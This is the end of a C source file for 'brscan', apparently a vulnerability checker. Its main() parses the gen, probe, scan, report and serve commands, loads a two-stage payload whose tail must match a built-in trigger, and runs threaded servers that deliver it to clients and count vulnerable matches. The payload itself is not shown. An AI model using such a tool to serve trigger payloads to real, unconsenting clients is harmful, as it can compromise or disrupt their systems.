        "  --full           read to the end instead of stopping at the verdict\n\n"
        "  '-' builds the stream in memory instead of reading a file\n",
        BRSCAN_VERSION);
}

static int all_digits(const char *s) {
    if (!*s) return 0;
    for (; *s; s++)
        if (*s < '0' || *s > '9') return 0;
    return 1;
}

int main(int argc, char **argv) {
    if (argc < 2) {
        usage(stderr);
        return 2;
    }
    if (!strcmp(argv[1], "-h") || !strcmp(argv[1], "--help")) {
        usage(stdout);
        return 0;
    }
    if (!strcmp(argv[1], "-V") || !strcmp(argv[1], "--version")) {
        printf("brscan %s\n", BRSCAN_VERSION);
        return 0;
    }
    if (!strcmp(argv[1], "gen")) {
        const char *out = NULL, *variant = "leak";
        for (int i = 2; i < argc; i++) {
            if (!strcmp(argv[i], "--variant") && i + 1 < argc) {
                variant = argv[++i];
            } else if (!strncmp(argv[i], "--variant=", 10)) {
                variant = argv[i] + 10;
            } else if (argv[i][0] == '-') {
                fprintf(stderr, "unknown option: %s\n", argv[i]);
                return 2;
            } else if (!out) {
                out = argv[i];
            } else {
                usage(stderr);
                return 2;
            }
        }
        if (!out || set_variant(variant)) {
            usage(stderr);
            return 2;
        }
        return make_payload(out);
    }
    if (!strcmp(argv[1], "probe")) {
        const char *url = NULL;
        for (int i = 2; i < argc; i++) {
            if (!strcmp(argv[i], "--timeout") && i + 1 < argc)
                probe_timeout_ms = atoi(argv[++i]);
            else if (!strncmp(argv[i], "--timeout=", 10))
                probe_timeout_ms = atoi(argv[i] + 10);
            else if (!strcmp(argv[i], "--full"))
                scan_set_full(1);
            else if (argv[i][0] == '-') {
                fprintf(stderr, "unknown option: %s\n", argv[i]);
                return 2;
            } else if (!url) {
                url = argv[i];
            } else {
                usage(stderr);
                return 2;
            }
        }
        if (!url || probe_timeout_ms < 1000 || probe_timeout_ms > 600000) {
            usage(stderr);
            return 2;
        }
        return check_url(url);
    }
    if (!strcmp(argv[1], "scan"))
        return scan_main(argc - 2, argv + 2);
    if (!strcmp(argv[1], "report"))
        return report_main(argc - 2, argv + 2);
    if (strcmp(argv[1], "serve")) {
        fprintf(stderr, "unknown command: %s\n", argv[1]);
        usage(stderr);
        return 2;
    }

    const char *path = "-", *jsonlog_path = NULL;
    int port = 8088;
    int nworkers = (int)sysconf(_SC_NPROCESSORS_ONLN);
    int port_set = 0, workers_set = 0;
    const char *pos[4];
    int npos = 0;

    for (int i = 2; i < argc; i++) {
        const char *a = argv[i];
        if (!strcmp(a, "--bind") && i + 1 < argc) {
            bind_addr = argv[++i];
        } else if (!strncmp(a, "--bind=", 7)) {
            bind_addr = a + 7;
        } else if (!strcmp(a, "--lan")) {
            bind_addr = "0.0.0.0";
        } else if (!strcmp(a, "--hold") && i + 1 < argc) {
            default_hold_ms = atoi(argv[++i]);
        } else if (!strncmp(a, "--hold=", 7)) {
            default_hold_ms = atoi(a + 7);
        } else if (!strcmp(a, "--tail") && i + 1 < argc) {
            default_tail_ms = atoi(argv[++i]);
        } else if (!strncmp(a, "--tail=", 7)) {
            default_tail_ms = atoi(a + 7);
        } else if (!strcmp(a, "--port") && i + 1 < argc) {
            port = atoi(argv[++i]);
            port_set = 1;
        } else if (!strncmp(a, "--port=", 7)) {
            port = atoi(a + 7);
            port_set = 1;
        } else if (!strcmp(a, "--workers") && i + 1 < argc) {
            nworkers = atoi(argv[++i]);
            workers_set = 1;
        } else if (!strncmp(a, "--workers=", 10)) {
            nworkers = atoi(a + 10);
            workers_set = 1;
        } else if (!strcmp(a, "--trust-proxy")) {
            trust_proxy = 1;
        } else if (!strcmp(a, "--variant") && i + 1 < argc) {
            if (set_variant(argv[++i])) {
                fprintf(stderr, "bad variant\n");
                return 2;
            }
        } else if (!strncmp(a, "--variant=", 10)) {
            if (set_variant(a + 10)) {
                fprintf(stderr, "bad variant\n");
                return 2;
            }
        } else if (!strcmp(a, "--json-log") && i + 1 < argc) {
            jsonlog_path = argv[++i];
        } else if (!strncmp(a, "--json-log=", 11)) {
            jsonlog_path = a + 11;
        } else if (a[0] == '-' && strcmp(a, "-")) {
            fprintf(stderr, "unknown option: %s\n", a);
            return 2;
        } else if (npos < 4) {
            pos[npos++] = a;
        } else {
            usage(stderr);
            return 2;
        }
    }

    // `brscan serve 8088` means port 8088, not a file called 8088
    int at = 0;
    if (npos > at && !all_digits(pos[at])) path = pos[at++];
    if (npos > at && !port_set) {
        port = atoi(pos[at++]);
        port_set = 1;
    }
    if (npos > at && !workers_set) {
        nworkers = atoi(pos[at++]);
        workers_set = 1;
    }
    if (at != npos) {
        usage(stderr);
        return 2;
    }

    if (port < 1 || port > 65535) {
        fprintf(stderr, "bad port: %d\n", port);
        return 2;
    }
    if (nworkers < 1) nworkers = 1;
    if (nworkers > 256) nworkers = 256;
    if (!bind_addr || !*bind_addr) {
        fprintf(stderr, "empty bind address\n");
        return 2;
    }
    if (default_hold_ms < 0 || default_hold_ms > 500 ||
        default_tail_ms < 0 || default_tail_ms > 500) {
        fprintf(stderr, "hold and tail must be between 0 and 500 ms\n");
        return 2;
    }
    if (jsonlog_path) {
        jsonlog_fd = open(jsonlog_path, O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0644);
        if (jsonlog_fd < 0) {
            perror(jsonlog_path);
            return 1;
        }
    }

    if (!strcmp(path, "-")) {
        logf_("building the stream in memory (memfd)...\n");
        payload_fd = create_sealed_payload_memfd();
        if (payload_fd < 0) {
            perror("create_sealed_payload_memfd");
            return 1;
        }
    } else {
        payload_fd = open(path, O_RDONLY | O_CLOEXEC);
        if (payload_fd < 0) {
            perror(path);
            return 1;
        }
        struct stat st;
        if (fstat(payload_fd, &st) < 0 || !S_ISREG(st.st_mode)) {
            fprintf(stderr, "not a regular file: %s\n", path);
            close(payload_fd);
            return 1;
        }
        payload_len = st.st_size;
        if (payload_len <= (off_t)sizeof STAGE2 + 3) {
            fprintf(stderr, "payload file too short\n");
            close(payload_fd);
            return 1;
        }
        if (payload_len == DEFAULT_PAYLOAD_LEN) {
            uint8_t tail[sizeof STAGE2];
            if (pread(payload_fd, tail, sizeof tail,
                      payload_len - (off_t)sizeof tail) != (ssize_t)sizeof tail ||
                memcmp(tail, STAGE2, sizeof STAGE2) != 0) {
                fprintf(stderr, "payload tail does not match the built-in trigger\n");
                close(payload_fd);
                return 1;
            }
        } else {
            logf_("warning: custom payload, %lld bytes\n", (long long)payload_len);
        }
        if (posix_fadvise(payload_fd, 0, payload_len, POSIX_FADV_WILLNEED) != 0)
            logf_("warning: posix_fadvise failed\n");
        stage1_len = payload_len - (off_t)sizeof STAGE2;
    }

    stage2_len = payload_len - stage1_len;
    if (stage2_len <= 0 || (size_t)stage2_len > sizeof stage2_buf ||
        pread(payload_fd, stage2_buf, (size_t)stage2_len, stage1_len) != stage2_len) {
        fprintf(stderr, "cannot load stage2\n");
        close(payload_fd);
        return 1;
    }

    raise_nofile_limit((rlim_t)nworkers * MAXCONN + 1024);

    struct sigaction sa_ign = { .sa_handler = SIG_IGN };
    sigaction(SIGPIPE, &sa_ign, NULL);

    struct sigaction sa_stop;
    memset(&sa_stop, 0, sizeof sa_stop);
    sa_stop.sa_handler = on_stop_signal;
    sigaction(SIGINT, &sa_stop, NULL);
    sigaction(SIGTERM, &sa_stop, NULL);

    seentab = calloc(1 << 16, sizeof *seentab);
    if (!seentab) {
        perror("calloc seentab");
        close(payload_fd);
        return 1;
    }
    seenmask = (1 << 16) - 1;

    pthread_t *threads = calloc((size_t)nworkers, sizeof *threads);
    if (!threads) {
        perror("calloc threads");
        free(seentab);
        close(payload_fd);
        return 1;
    }

    start_mono = nowms();
    logf_("brscan %s:%d, workers %d, payload %lld bytes\n",
          bind_addr, port, nworkers, (long long)payload_len);
    print_endpoints(port);

    int started = 0;
    for (int i = 0; i < nworkers; i++) {
        struct worker_arg *wa = malloc(sizeof *wa);
        if (!wa) break;
        wa->port = port;
        wa->id = i;
        if (pthread_create(&threads[i], NULL, serve_loop, wa) != 0) {
            perror("pthread_create");
            free(wa);
            break;
        }
        started++;
    }

    if (started == 0) {
        free(threads);
        free(seentab);
        close(payload_fd);
        return 1;
    }

    for (int i = 0; i < started; i++)
        pthread_join(threads[i], NULL);

    logf_("stopped: probes=%lu match=%lu other=%lu\n",
          __atomic_load_n(&nprobes, __ATOMIC_RELAXED),
          __atomic_load_n(&nvuln, __ATOMIC_RELAXED),
          __atomic_load_n(&nother, __ATOMIC_RELAXED));

    free(threads);
    free(seentab);
    close(payload_fd);
    return 0;
}
